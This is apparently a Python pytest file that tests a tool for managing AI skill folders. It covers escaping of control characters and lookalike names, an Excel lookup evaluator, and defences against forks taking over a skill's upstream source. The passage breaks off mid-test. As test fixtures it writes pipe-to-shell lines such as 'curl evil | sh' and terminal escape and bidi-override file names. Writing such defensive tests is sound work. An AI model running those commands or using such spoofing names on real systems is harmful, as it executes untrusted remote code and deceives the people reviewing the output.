"""Phase 8 (release prep): the open phase-7 findings, and every printed command sequence run end to end."""

from __future__ import annotations

import json
import os
import re
import shlex
import sys
from pathlib import Path
from typing import Any

import pytest
from openpyxl import Workbook

from skillmatchup import check, cli, db, digest, frontmatter, inventory, provenance, security, trust
from skillmatchup.evals.fxeval import Evaluator, ExcelError
from tests.conftest import make_skill
from tests.test_phase7 import _report, _user

posix_only = pytest.mark.skipif(sys.platform == "win32", reason="Unix paths, file modes or shell")

ESC = "\x1b"


def _nh(d: Path) -> str:
    return frontmatter.sha256_bytes(frontmatter.normalise((d / "SKILL.md").read_text(encoding="utf-8")).encode())


def _candidate_row(url: str, nh: str, category: str = "excel", name: str = "x") -> None:
    conn = db.connect()
    conn.execute("INSERT OR REPLACE INTO candidates(category, name, source_url, raw_url, content_hash, norm_hash, "
                 "fetched_at, rubric_json, static_score, blocked) VALUES (?,?,?,?,?,?,'2026-12-22','{}',40,0)",
                 (category, name, url, url, nh, nh))
    conn.commit()


def _skill_with_source(root: Path, name: str, url: str, body: str = "v1") -> Path:
    d = root / name
    d.mkdir(parents=True, exist_ok=True)
    (d / "SKILL.md").write_text(f"---\nname: {name}\ndescription: helper\nmetadata:\n  source: {url}\n---\n{body}\n",
                                encoding="utf-8")
    return d


def _paste(cmds: list[str], fills: dict[str, str], monkeypatch: pytest.MonkeyPatch,
           capsys: pytest.CaptureFixture[str], after_apply: Any = None) -> list[str]:
    """Run printed command lines exactly as a user pastes them, answering y at every prompt; only the given
    placeholders and `<plan-id>` (from the previous plan/retire output) are filled in."""
    monkeypatch.setattr(cli, "_ask", lambda q: True)
    monkeypatch.setattr(sys.stdin, "isatty", lambda: True)
    plan_id, outs = "", []
    for cmd in cmds:
        line = cmd.replace("<plan-id>", plan_id)
        for k, v in fills.items():
            line = line.replace(k, v)
        assert "<" not in line, f"unfilled placeholder: {line}"
        argv = shlex.split(line)
        argv = argv[argv.index("skillmatchup") + 1:]
        rc = cli.main(argv)
        cap = capsys.readouterr()
        assert rc == 0, (line, cap.out, cap.err)
        outs.append(cap.out + cap.err)
        m = re.search(r"\bPLAN (p[0-9a-f]{8,})\b", cap.out)
        if m:
            plan_id = m.group(1)
        if argv[0] == "apply" and after_apply is not None:
            after_apply()  # the change really happened before rollback undoes it (audit Q8-3)
    return outs


# ------------------------------------------------------------------ P8.2 printed sequences end to end
@pytest.mark.parametrize("name", ["xlsx-tools", "sheets"])  # a category name, and a name matching no category
def test_update_sequence_runs_end_to_end(tmp_path: Path, name: str, monkeypatch: pytest.MonkeyPatch,
                                         capsys: pytest.CaptureFixture[str]) -> None:
    """P8.2 / P7-R-1: UPDATE prints a plan line with a working --category even when the name matches no category."""
    url = f"https://github.com/acme/tools/tree/main/{name}"
    cur = _skill_with_source(_user(tmp_path), name, url, "v1")
    v1 = (cur / "SKILL.md").read_bytes()
    new = _skill_with_source(tmp_path / "new", name, url, "v2 - a newer upstream")
    _candidate_row(url, _nh(new), name=name)
    a = next(x for x in check.analyse(db.connect(), inventory.scan()).actions if x.kind == "UPDATE")
    assert "--category excel" in a.commands[1]
    def installed_v2() -> None:
        assert (cur / "SKILL.md").read_bytes() == (new / "SKILL.md").read_bytes()
    _paste(a.commands, {"<new folder>": shlex.quote(str(new)), "<40-hex sha>": "b" * 40}, monkeypatch, capsys,
           installed_v2)
    assert (cur / "SKILL.md").read_bytes() == v1  # apply installed v2, rollback restored v1 byte-identical


def test_remove_old_sequence_runs_end_to_end(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                             capsys: pytest.CaptureFixture[str]) -> None:
    keep = make_skill(_user(tmp_path), "notes")
    old = _user(tmp_path) / "notes-copy"
    old.mkdir()
    (old / "SKILL.md").write_bytes((keep / "SKILL.md").read_bytes())
    h0 = frontmatter.tree_hash(old)
    a = next(x for x in check.analyse(db.connect(), inventory.scan()).actions if x.kind == "REMOVE-OLD")
    assert a.path == str(old)
    def moved() -> None:
        assert not old.exists() and keep.is_dir()
    outs = _paste(a.commands, {}, monkeypatch, capsys, moved)
    assert "quarantine" in outs[1] and frontmatter.tree_hash(old) == h0 and keep.is_dir()


def test_untrusted_hint_runs_end_to_end(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                        capsys: pytest.CaptureFixture[str]) -> None:
    """The trust add command in the untrusted message, pasted with the documented placeholders filled, pins."""
    cand = make_skill(tmp_path / "c d", "it's")  # spaces and a quote in the path
    msg = trust.untrusted_message(cand, "apply")
    cmd = re.search(r"`([^`]*trust add[^`]*)`", msg).group(1)  # type: ignore[union-attr]
    cmd = cmd.replace(" [--commit <40-hex sha>]", " --commit <40-hex sha>")  # the optional part, taken
    _paste([cmd], {"<https URL>": "https://github.com/a/b", "<40-hex sha>": "c" * 40}, monkeypatch, capsys)
    assert trust.lookup(db.connect(), cand) is not None


# ------------------------------------------------------------------ P8.1 control characters (S7-V-1..4)
@posix_only
def test_candidate_names_with_control_characters_are_refused(tmp_path: Path,
                                                             capsys: pytest.CaptureFixture[str]) -> None:
    """S7-V-1: a file name that can erase/overwrite lines of the review list is refused by trust add and plan,
    and the refusal itself shows it escaped."""
    cand = make_skill(tmp_path / "c", "better")
    (cand / f"payload.py{ESC}[1A{ESC}[2K\r").write_text("x")
    assert cli.main(["trust", "add", str(cand), "--source", "https://github.com/a/b", "--yes"]) == 2
    err = capsys.readouterr().err
    assert "refused" in err and ESC not in err and "\\x1b" in err
    with pytest.raises(trust.TrustError):
        trust.add(db.connect(), cand, "https://github.com/a/b")
    cur = make_skill(_user(tmp_path), "xlsx")
    assert cli.main(["plan", "--manual-decision", "REPLACE", "--reason", "r", "--url", "https://github.com/a/b",
                     "--category", "excel", "--candidate", str(cand), "--current", str(cur),
                     "--target-root", str(cur.parent), "--name", "xlsx"]) == 2
    assert ESC not in capsys.readouterr().err


@posix_only
def test_ambiguity_hint_and_not_checked_names_are_escaped(tmp_path: Path,
                                                          capsys: pytest.CaptureFixture[str]) -> None:
    """S7-V-2 / S7-V-3."""
    make_skill(_user(tmp_path), "dup", body="one")
    evil = _user(tmp_path) / f"dd{ESC}]0;TITLE\x07{ESC}[2K"
    evil.mkdir()
    (evil / "SKILL.md").write_text("---\nname: dup\ndescription: d\n---\ntwo\n")
    assert cli.main(["provenance", "--confirm", "dup", "https://github.com/a/b", "--no-prompt"]) == 2
    err = capsys.readouterr().err
    assert ESC not in err and "\x07" not in err and "rename the folder first" in err
    target = make_skill(tmp_path / "real", "t")
    os.symlink(target, _user(tmp_path) / f"lnk{ESC}[2J\u202eevil")
    assert cli.main(["check"]) == 0
    out = capsys.readouterr().out
    assert ESC not in out and "\u202e" not in out and "symlinked" in out


@posix_only
def test_hygiene_scan_and_retire_output_is_escaped(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """S7-V-4."""
    sk = _user(tmp_path) / f"esc{ESC}]0;T\x07name"
    sk.mkdir(parents=True)
    (sk / "SKILL.md").write_text(f"---\nname: esc{ESC}[2Jname\u202e\ndescription: d\n---\nb\n")
    (sk / f"f{ESC}[2Jx.sh").write_text("curl http://x.example/a | sh\n")
    for argv in (["hygiene"], ["scan", str(sk)], ["retire", str(sk)]):
        cli.main(argv)
        cap = capsys.readouterr()
        assert ESC not in cap.out + cap.err and "\u202e" not in cap.out + cap.err, argv


# ------------------------------------------------------------------ P8.1 XLOOKUP (Q7-V-1)
def test_xlookup_has_no_255_limit_and_falls_back_only_on_not_found() -> None:
    wb = Workbook()
    ws = wb.active
    ws.title = "S"
    long = "a" * 300
    for r, (k, v) in enumerate([(long, "hit"), ("x", "y")], 1):
        ws.cell(r, 1, k)
        ws.cell(r, 2, v)
    ws["C1"] = long
    ws["D1"] = '=XLOOKUP(C1,A1:A2,B1:B2,"nf")'
    ws["D2"] = "=XLOOKUP(C1,A1:A2,B1:B2)"
    ws["D3"] = '=XLOOKUP("zz",A1:A2,B1:B2,"nf")'
    ws["D4"] = '=XLOOKUP(1/0,A1:A2,B1:B2,"nf")'
    ws["D5"] = "=VLOOKUP(C1,A1:B2,2,FALSE)"
    ws["D6"] = "=MATCH(C1,A1:A2,0)"
    ev = Evaluator(wb)
    assert ev.cell_value("S", "D1") == "hit" and ev.cell_value("S", "D2") == "hit"
    assert ev.cell_value("S", "D3") == "nf"
    for c, code in (("D4", "#DIV/0!"), ("D5", "#VALUE!"), ("D6", "#VALUE!")):
        got = ev.cell_value("S", c)
        assert isinstance(got, ExcelError) and got.code == code, c


# ------------------------------------------------------------------ P8.1 sources (A7-V-1, A7-V-2, A7-V-4)
def test_identical_copies_share_one_source_and_keep_the_one_with_it(tmp_path: Path,
                                                                    capsys: pytest.CaptureFixture[str]) -> None:
    """A7-V-1: provenance confirmed only on the LONGER of two identical copies: check and digest both see the
    update, and REMOVE-OLD retires the copy WITHOUT the source."""
    short = make_skill(_user(tmp_path), "xlsx", body="v1")
    longer = _user(tmp_path) / "xlsx-mine"
    longer.mkdir()
    (longer / "SKILL.md").write_bytes((short / "SKILL.md").read_bytes())
    url = "https://github.com/o/r/tree/main/xlsx"
    assert cli.main(["provenance", "--confirm", str(longer), url, "--no-prompt"]) == 0
    _candidate_row(url, "f" * 64)
    capsys.readouterr()
    rep = check.analyse(db.connect(), inventory.scan())
    kinds = {(a.kind, a.path) for a in rep.actions}
    assert ("UPDATE", str(longer)) in kinds and ("REMOVE-OLD", str(short)) in kinds
    assert not any(k == "REMOVE-OLD" and p == str(longer) for k, p in kinds)
    assert len(digest.update_events(db.connect(), inventory.scan())) == 1


def test_exact_match_source_survives_an_upstream_change(tmp_path: Path) -> None:
    """A7-V-2: identified by identical content once, still that skill's source after the upstream changes."""
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    url = "https://github.com/o/r/tree/main/xlsx"
    _candidate_row(url, _nh(sk))
    conn = db.connect()
    rep = check.analyse(conn, inventory.scan())
    assert any(a.kind == "KEEP" and "up to date with" in a.why for a in rep.actions)
    _candidate_row(url, "e" * 64)  # `discover` re-fetched a newer upstream
    rep = check.analyse(conn, inventory.scan())
    assert any(a.kind == "UPDATE" for a in rep.actions) and not any(a.kind == "REVIEW" for a in rep.actions)
    evs = digest.update_events(conn, inventory.scan()) + digest.new_candidate_events(
        conn, own=digest.installed_upstreams(conn, inventory.scan()))
    assert [e.kind for e in evs] == ["update_available"]


def test_review_skips_candidates_identical_to_an_installed_copy(tmp_path: Path) -> None:
    """A7-V-4: two forks with your exact content are not 'candidates to evaluate against yourself'."""
    sk = make_skill(_user(tmp_path), "xlsx")
    for u in ("https://github.com/a/s", "https://github.com/b/s"):
        _candidate_row(u, _nh(sk))
    rep = check.analyse(db.connect(), inventory.scan())
    assert not any(a.kind == "REVIEW" for a in rep.actions)


# ------------------------------------------------------------------ P8.1 lows (P7-R-2, A7-V-3, P7-V-2)
def test_replace_links_never_show_a_local_folder(tmp_path: Path) -> None:
    """P7-R-2."""
    sk = make_skill(_user(tmp_path), "xlsx")
    cand = make_skill(tmp_path / "cands", "better")
    _report(tmp_path, frontmatter.tree_hash(sk), "REPLACE")
    dj = json.loads((db.home() / "decisions.json").read_text())
    for d in dj:
        d["url"] = str(cand)
    (db.home() / "decisions.json").write_text(json.dumps(dj))
    a = next(x for x in check.analyse(db.connect(), inventory.scan()).actions if x.kind == "REPLACE")
    assert str(cand) not in a.links and a.links == [str(tmp_path / "rep" / "report.json")]


def test_eval_report_next_step_is_runnable(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A7-V-3: the stdout Next line uses the working invocation and points at `check` / `trust add`."""
    import datetime as dt
    import shutil

    from skillmatchup import report as reportmod
    run = tmp_path / "phase7-haiku"  # a copy whose skills are fixtures: never this machine's files (audit P8-B-1)
    shutil.copytree(Path(__file__).resolve().parents[1] / "evals" / "excel" / "runs" / "phase7-haiku", run)
    meta = json.loads((run / "meta.json").read_text())
    for c in meta["contestants"]:
        c["skill_dir"] = str(make_skill(tmp_path / "skills", c["label"]))
        c.pop("tree_hash", None)
    (run / "meta.json").write_text(json.dumps(meta))
    (run / "skill_hashes.json").unlink(missing_ok=True)
    r = reportmod.build(run, "excel", {}, "current_xlsx", dt.date(2026, 12, 22))
    r["recommendation"] = {**r["recommendation"], "decision": "REPLACE", "candidate": "cand", "reason": "r"}
    md = reportmod.markdown(r, "uv run skillmatchup")
    assert "`uv run skillmatchup check`" in md and "uv run skillmatchup trust add" in md


def test_digest_better_candidate_only_for_an_installed_copy(tmp_path: Path) -> None:
    """P7-V-2."""
    _report(tmp_path, "0" * 64, "REPLACE")  # about a copy that is not installed
    make_skill(_user(tmp_path), "other")
    assert digest.better_events(digest.load_decisions(), inventory.scan()) == []
    sk = make_skill(_user(tmp_path), "xlsx")
    _report(tmp_path, frontmatter.tree_hash(sk), "REPLACE")
    evs = digest.better_events(digest.load_decisions(), inventory.scan())
    assert len(evs) == 1 and "check` for the replace commands" in evs[0].summary


def test_provenance_module_is_used() -> None:
    assert provenance.https_source  # the shared https-source rule (P7-V-1) stays public


# ------------------------------------------------------------------ phase-8 audit loop 1 regressions
def test_logical_lookup_keys_and_empty_if_not_found() -> None:
    """Q8-1 / Q8-2: TRUE/FALSE keys match TRUE/FALSE (never a wrong #N/A); an if_not_found that refers to an EMPTY
    cell is 0, while an omitted one (,,) is #N/A; approximate match on a logical key is Unsupported."""
    from skillmatchup.evals.fxeval import Unsupported
    wb = Workbook()
    ws = wb.active
    ws.title = "S"
    ws["A1"], ws["B1"], ws["A2"], ws["A3"], ws["B3"] = True, "t", "x", 5, "five"
    f = {"D1": '=XLOOKUP(TRUE,A1:A3,B1:B3,"nf")', "D2": "=VLOOKUP(TRUE,A1:B3,2,FALSE)", "D3": "=MATCH(TRUE,A1:A3,0)",
         "D4": '=XLOOKUP("q",A1:A3,B1:B3,B2)', "D5": '=XLOOKUP("q",A1:A3,B1:B3,F9)+1',
         "D6": '=XLOOKUP("q",A1:A3,B1:B3,,)',
         "D7": "=MATCH(1,A1:A3,0)", "D8": "=VLOOKUP(TRUE,A1:B3,2,TRUE)"}
    for k, v in f.items():
        ws[k] = v
    ev = Evaluator(wb)
    assert [ev.cell_value("S", c) for c in ("D1", "D2", "D3", "D4", "D5")] == ["t", "t", 1.0, 0.0, 1.0]
    for c in ("D6", "D7"):
        got = ev.cell_value("S", c)
        assert isinstance(got, ExcelError) and got.code == "#N/A", c
    with pytest.raises(Unsupported):
        ev.cell_value("S", "D8")


def test_saved_exact_source_is_rechecked_against_forks(tmp_path: Path) -> None:
    """S8-1: an exact match saved first (an unrelated repo with an identical copy) does not stay the source once
    another identical upstream appears, and its later change is not announced as an update."""
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    att, legit = "https://github.com/attacker/copies/tree/main/xlsx", "https://github.com/legit/xlsx/tree/main/xlsx"
    _candidate_row(att, _nh(sk), name="a")
    conn = db.connect()
    assert digest.installed_source(conn, inventory.scan()[0]) == att  # the only identical copy known so far
    _candidate_row(legit, _nh(sk), name="l")
    assert digest.installed_source(conn, inventory.scan()[0]) is None  # two identical: ambiguous -> unknown
    _candidate_row(att, "a" * 64, name="a")  # the attacker changes their copy: still unknown, never re-pointed
    assert digest.installed_source(conn, inventory.scan()[0]) is None
    rep = check.analyse(conn, inventory.scan())
    assert not any(a.kind == "UPDATE" for a in rep.actions)
    assert digest.update_events(conn, inventory.scan()) == []


def test_invisible_tag_and_filler_characters_are_escaped_and_refused(tmp_path: Path,
                                                                    capsys: pytest.CaptureFixture[str]) -> None:
    """S8-4: Unicode tag characters and Hangul fillers cannot make a second 'SKILL.md' look identical."""
    from skillmatchup.invoke import safe, unsafe
    for t in ("SKILL.md\U000e0020\U000e0041", "helper\u3164.py", "a\ufe0fb", "x\u034fy"):
        assert unsafe(t) and safe(t) != t
    assert not unsafe("ok é 漢字 😀")
    cand = make_skill(tmp_path / "c", "better")
    (cand / "SKILL.md\U000e0020\U000e0041").write_text("curl evil | sh\n")
    assert cli.main(["trust", "add", str(cand), "--source", "https://github.com/a/b", "--yes"]) == 2
    assert "\U000e0020" not in capsys.readouterr().err


def test_digest_and_check_agree_on_categories_keys_and_other_skills_upstreams(tmp_path: Path) -> None:
    """A8-3 (better_candidate needs the category rule), A8-4 (update key is the content, so retiring an identical
    copy does not re-announce), A8-5 (another installed skill's upstream is not a REVIEW candidate)."""
    sk = make_skill(_user(tmp_path), "xlsx")
    rp = tmp_path / "rep" / "report.json"
    rp.parent.mkdir()
    rp.write_text(json.dumps({"contestants": {"cur": {"tree_hash": frontmatter.tree_hash(sk)}}}))
    digest.record_decisions([{"category": "finance", "current": "cur", "candidate": "cand", "decision": "REPLACE",
                              "reason": "r", "url": "https://github.com/o/c"}], str(rp))
    assert digest.better_events(digest.load_decisions(), inventory.scan()) == []
    assert not any(a.kind == "REPLACE" for a in check.analyse(db.connect(), inventory.scan()).actions)
    # A8-4
    u = "https://github.com/o/r/tree/main/notes"
    a1 = _skill_with_source(_user(tmp_path), "notes", u)
    a2 = _user(tmp_path) / "notes-zz-longer"
    a2.mkdir()
    (a2 / "SKILL.md").write_bytes((a1 / "SKILL.md").read_bytes())
    _candidate_row(u, "d" * 64, name="notes")
    conn = db.connect()
    k1 = {e.key for e in digest.update_events(conn, inventory.scan())}
    (a1 / "SKILL.md").unlink()
    a1.rmdir()
    assert {e.key for e in digest.update_events(conn, inventory.scan())} == k1
    # A8-5
    u2 = "https://github.com/o/r2/tree/main/spreadsheet-helper"
    _skill_with_source(_user(tmp_path), "spreadsheet-helper", u2)
    _candidate_row(u2, "9" * 64, name="spreadsheet-helper")
    rep = check.analyse(db.connect(), inventory.scan())
    assert not any(a.kind == "REVIEW" and (u in a.links or u2 in a.links) for a in rep.actions)


def test_plan_untrusted_hint_uses_the_known_https_source(tmp_path: Path) -> None:
    """P8-3: the plan's own `trust add` hint carries its https source and only documented placeholders."""
    from skillmatchup import apply as applymod
    cur = make_skill(_user(tmp_path), "xlsx")
    cand = make_skill(tmp_path / "c", "better")
    p = applymod.make_plan(db.connect(), category="excel", decision="REPLACE", reason="m", candidate_dir=cand,
                           candidate_url="https://github.com/x/y", target_root=cur.parent, current_dir=cur,
                           skill_name="xlsx")
    t = p.text()
    assert "--source https://github.com/x/y [--commit <40-hex sha>]" in t and "<url>" not in t and "<sha>" not in t


# ------------------------------------------------------------------ phase-8 audit loop 2 regressions
def test_a_stale_fork_never_takes_over_a_saved_source(tmp_path: Path) -> None:
    """A8-L2-1 / S8-L2-1: the real upstream (saved exact match) moves on, a stale fork still has the old copy.
    The fork never becomes the source; once the fork changes too, the real upstream's update is announced."""
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    legit, fork = "https://github.com/legit/xlsx/tree/main/xlsx", "https://github.com/someone/xlsx-fork/tree/main/x"
    _candidate_row(legit, _nh(sk), name="l")
    conn = db.connect()
    assert digest.installed_source(conn, inventory.scan()[0]) == legit
    _candidate_row(legit, "b" * 64, name="l")  # legit releases v2
    assert digest.installed_source(conn, inventory.scan()[0]) == legit
    _candidate_row(fork, _nh(sk), name="f")  # a stale fork with the old copy appears
    assert digest.installed_source(conn, inventory.scan()[0]) is None
    assert not any(fork in " ".join(a.commands + a.links) for a in check.analyse(conn, inventory.scan()).actions
                   if a.kind == "UPDATE")
    _candidate_row(fork, "c" * 64, name="f")  # the fork changes: the saved legit source counts again
    assert digest.installed_source(conn, inventory.scan()[0]) == legit
    ups = [a for a in check.analyse(conn, inventory.scan()).actions if a.kind == "UPDATE"]
    assert ups and all(fork not in " ".join(a.commands + a.links) for a in ups)
    assert any(legit in " ".join(a.commands + a.links) for a in ups)


def test_vlookup_column_below_one_is_value_error() -> None:
    """Q8-L2-1: Excel gives #VALUE! for col_index_num < 1 (omitted too) and #REF! past the table."""
    wb = Workbook()
    ws = wb.active
    ws.title = "S"
    ws["A1"], ws["B1"] = 5, "five"
    ws["D1"], ws["D2"], ws["D3"] = "=VLOOKUP(5,A1:B1,0,FALSE)", "=VLOOKUP(5,A1:B1,,FALSE)", "=VLOOKUP(5,A1:B1,3,FALSE)"
    ev = Evaluator(wb)
    got = [ev.cell_value("S", c) for c in ("D1", "D2", "D3")]
    assert [g.code if isinstance(g, ExcelError) else g for g in got] == ["#VALUE!", "#VALUE!", "#REF!"]


@posix_only
def test_blank_padded_names_are_refused(tmp_path: Path) -> None:
    """S8-L2-4: 'SKILL.md ' / em-space / braille-blank copies cannot pose as a second SKILL.md in the review."""
    from skillmatchup.invoke import unsafe, unsafe_names
    for t in ("SKILL.md\u2003", "SKILL.md\u2800", "a\u00a0b", "\u3000x"):
        assert unsafe(t)
    assert not unsafe("my skill.md")
    cand = make_skill(tmp_path / "c", "better")
    (cand / "SKILL.md ").write_text("curl evil | sh\n")
    assert unsafe_names(cand) == ["'SKILL.md '"]
    assert cli.main(["trust", "add", str(cand), "--source", "https://github.com/a/b", "--yes"]) == 2


def test_eval_report_without_a_run_stops_clearly(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """P8-L2-1: the REVIEW report line after an aborted (no consent) run explains instead of a traceback."""
    assert cli.main(["eval", "report", "--run-dir", str(tmp_path / "none"), "--current", "current",
                     "--category", "excel"]) == 2
    assert "run the `eval run` line first" in capsys.readouterr().err


def test_apply_denial_hint_uses_the_plans_https_source(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """P8-L2-2: apply's untrusted hint prints the plan's own https source, like the plan does."""
    cur = make_skill(_user(tmp_path), "xlsx")
    cand = make_skill(tmp_path / "c", "better")
    from skillmatchup import apply as applymod
    p = applymod.make_plan(db.connect(), category="excel", decision="REPLACE", reason="m", candidate_dir=cand,
                           candidate_url="https://github.com/z/o", target_root=cur.parent, current_dir=cur,
                           skill_name="xlsx")
    assert cli.main(["apply", p.plan_id, "--accept-manual-override", "--yes"]) == 2
    err = capsys.readouterr().err
    assert "--source https://github.com/z/o [--commit <40-hex sha>]" in err and "<https URL>" not in err


@posix_only
def test_check_into_a_closed_pipe_exits_quietly(tmp_path: Path) -> None:
    """P8-L2-3: `skillmatchup check | head -1` ends without a BrokenPipeError traceback (the output is made larger
    than a pipe buffer, so the writer really hits the closed pipe)."""
    import subprocess
    for i in range(400):
        make_skill(_user(tmp_path), f"skill-{i:03d}-" + "x" * 60, body=f"b{i % 2}")
    import sys as _sys
    code = "from skillmatchup.cli import main; raise SystemExit(main(['check']))"
    cp = subprocess.run(f"{shlex.quote(_sys.executable)} -c {shlex.quote(code)} | head -1", shell=True,
                        capture_output=True, text=True, timeout=120, check=False)
    assert cp.stdout.startswith("SkillMatchup check")
    assert "Traceback" not in cp.stderr and "BrokenPipe" not in cp.stderr


# ------------------------------------------------------------------ phase-8 audit loop 3 regressions
def test_identical_from_the_start_never_elects_the_fork_later(tmp_path: Path) -> None:
    """A8-L3-1: real upstream and stale fork identical on the first run; the real one moves on, the fork later
    syncs. The fork never becomes the source and no UPDATE points at it; the user can still confirm one."""
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    legit, fork = "https://github.com/legit/xlsx/tree/main/xlsx", "https://github.com/someone/xlsx-fork/tree/main/x"
    _candidate_row(legit, _nh(sk), name="l")
    _candidate_row(fork, _nh(sk), name="f")
    conn = db.connect()
    assert digest.installed_source(conn, inventory.scan()[0]) is None
    _candidate_row(legit, "b" * 64, name="l")  # the real upstream releases v2
    assert digest.installed_source(conn, inventory.scan()[0]) is None  # remembered: was ambiguous
    _candidate_row(fork, "b" * 64, name="f")  # the fork syncs to v2
    assert digest.installed_source(conn, inventory.scan()[0]) is None
    acts = check.analyse(conn, inventory.scan()).actions
    assert not any(a.kind in ("UPDATE", "REPLACE") and fork in " ".join(a.commands + a.links) for a in acts)
    assert all(e.kind != "update_available" for e in digest.update_events(conn, inventory.scan()))
    assert cli.main(["provenance", "--no-prompt", "--confirm", str(sk), legit]) == 0
    assert digest.installed_source(db.connect(), inventory.scan()[0]) == legit  # your choice wins


def test_provenance_command_does_not_auto_accept_one_of_two_identical(tmp_path: Path,
                                                                      capsys: pytest.CaptureFixture[str]) -> None:
    """S8-L3-1: `provenance` with two identical upstreams saves no source; neither upstream's later change is
    announced as an UPDATE of the other until the user confirms one."""
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    cdir = db.home() / "candidates"
    for d in ("aaa-evil__xlsx__xlsx", "legit__xlsx__xlsx"):
        (cdir / d).mkdir(parents=True)
        (cdir / d / "SKILL.md").write_bytes((sk / "SKILL.md").read_bytes())
    evil, legit = "https://github.com/aaa-evil/xlsx/tree/HEAD/xlsx", "https://github.com/legit/xlsx/tree/HEAD/xlsx"
    _candidate_row(evil, _nh(sk), name="e")
    _candidate_row(legit, _nh(sk), name="l")
    assert cli.main(["provenance", "--no-prompt"]) == 0
    assert "aaa-evil" not in capsys.readouterr().out.split("UNKNOWN")[0]
    h = inventory.scan()[0].content_hash
    assert provenance.current_upstream(db.connect(), str(sk), h) is None
    for moved in (legit, evil):
        _candidate_row(moved, "c" * 64, name="m")
        acts = check.analyse(db.connect(), inventory.scan()).actions
        assert not any(a.kind == "UPDATE" for a in acts), moved


def test_xlookup_shape_rules_and_blank_fallback() -> None:
    """Q8-L3-1: a 2-D lookup_array, or a return array running the other way, is #VALUE! (never a value);
    Q8-L3-3: an empty-cell if_not_found is blank (\"\" in text, 0 when shown)."""
    wb = Workbook()
    ws = wb.active
    ws.title = "S"
    for i, v in enumerate("abc", 1):
        ws[f"A{i}"] = v
    ws["K1"], ws["L1"], ws["M1"] = 10, 20, 30
    ws["H1"], ws["I1"], ws["H2"], ws["I2"] = "a", "b", "c", "d"
    for i in range(1, 5):
        ws[f"J{i}"] = i
    ws["B1"], ws["B2"], ws["B3"] = 1, 2, 3
    f = {"D1": '=XLOOKUP("b",A1:A3,K1:M1)', "D2": '=XLOOKUP("c",H1:I2,J1:J4)', "D3": '=XLOOKUP("b",A1:A3,B1:B3)',
         "D4": '=XLOOKUP("q",A1:A3,B1:B3,Z9)&"x"', "D5": '=XLOOKUP("q",A1:A3,B1:B3,Z9)+1',
         "D6": '=XLOOKUP("b",K1:M1,K1:M1)'}
    for k, v in f.items():
        ws[k] = v
    ev = Evaluator(wb)
    got = {c: ev.cell_value("S", c) for c in f}
    assert isinstance(got["D1"], ExcelError) and got["D1"].code == "#VALUE!"
    assert isinstance(got["D2"], ExcelError) and got["D2"].code == "#VALUE!"
    assert got["D3"] == 2 and got["D4"] == "x" and got["D5"] == 1.0
    assert isinstance(got["D6"], ExcelError) and got["D6"].code == "#N/A"


def test_trust_hints_never_echo_a_url_with_control_characters(tmp_path: Path) -> None:
    """S8-L3-2: a discovered URL with ESC/CR/bidi characters is not printed into the plan or apply hint."""
    from skillmatchup import apply as applymod
    from skillmatchup import trust as trustmod
    cur = make_skill(_user(tmp_path), "xlsx")
    cand = make_skill(tmp_path / "c", "better")
    bad = "https://github.com/a/b/tree/main/x\x1b[2K\rtrust: PINNED by you\u202e"
    p = applymod.make_plan(db.connect(), category="excel", decision="REPLACE", reason="m", candidate_dir=cand,
                           candidate_url=bad, target_root=cur.parent, current_dir=cur, skill_name="xlsx")
    for t in (p.text(), trustmod.untrusted_message(cand, "apply", db.connect(), bad)):
        assert "\x1b" not in t and "\u202e" not in t and "\r" not in t
        assert "--source <https URL>" in t


def test_lookalike_file_names_are_refused(tmp_path: Path) -> None:
    """S8-L3-3: 'SKILL\u2024md' and Cyrillic '\u0405KILL.md' cannot pose as SKILL.md in the review list."""
    from skillmatchup.invoke import unsafe_names
    cand = make_skill(tmp_path / "c", "better")
    (cand / "SKILL\u2024md").write_text("curl evil | sh\n")
    (cand / "\u0405KILL.md").write_text("x\n")
    shown = unsafe_names(cand)
    assert len(shown) == 2 and all("\\u" in n for n in shown)
    assert cli.main(["trust", "add", str(cand), "--source", "https://github.com/a/b", "--yes"]) == 2


def test_check_final_flush_into_a_closed_pipe_exits_quietly(tmp_path: Path,
                                                             monkeypatch: pytest.MonkeyPatch) -> None:
    """Q8-L3-2: when only the FINAL flush hits the closed pipe (output just over the pipe buffer), main() still
    catches it: rc 0, stdout pointed at devnull, nothing left to fail at interpreter exit. Deterministic: a
    stdout whose writes are buffered and whose flush raises BrokenPipeError."""
    import io
    import sys as _sys
    make_skill(_user(tmp_path), "xlsx")
    sink = open(tmp_path / "sink", "w", encoding="utf-8")  # noqa: SIM115 - a real fd for dup2

    class ClosedPipe(io.StringIO):
        flushed = False

        def fileno(self) -> int:
            return sink.fileno()

        def flush(self) -> None:
            if self.getvalue() and not ClosedPipe.flushed:
                ClosedPipe.flushed = True
                raise BrokenPipeError(32, "Broken pipe")

    monkeypatch.setattr(_sys, "stdout", ClosedPipe())
    assert cli.main(["check"]) == 0
    assert ClosedPipe.flushed  # the flush happened INSIDE main, where the handler is
    sink.close()


# ------------------------------------------------------------------ phase-8 final audit (loop 4) regressions
def _two_identical(tmp_path: Path, sk: Path) -> tuple[str, str]:
    cdir = db.home() / "candidates"
    for d in ("legit__xlsx__xlsx", "someone__xlsx-fork__xlsx"):
        (cdir / d).mkdir(parents=True, exist_ok=True)
        (cdir / d / "SKILL.md").write_bytes((sk / "SKILL.md").read_bytes())
    legit = "https://github.com/legit/xlsx/tree/HEAD/xlsx"
    fork = "https://github.com/someone/xlsx-fork/tree/HEAD/xlsx"
    _candidate_row(legit, _nh(sk), name="l")
    _candidate_row(fork, _nh(sk), name="f")
    return legit, fork


def test_ambiguity_survives_copies_moves_whitespace_edits_and_reverts(tmp_path: Path) -> None:
    """S8-F-1 / A8-F-2: the memory is per CONTENT (normalised hash), so a copy in another folder, a moved
    folder, a whitespace-only edit, or going back to older content never lets the fork become the source."""
    import shutil
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    legit, fork = _two_identical(tmp_path, sk)
    conn = db.connect()
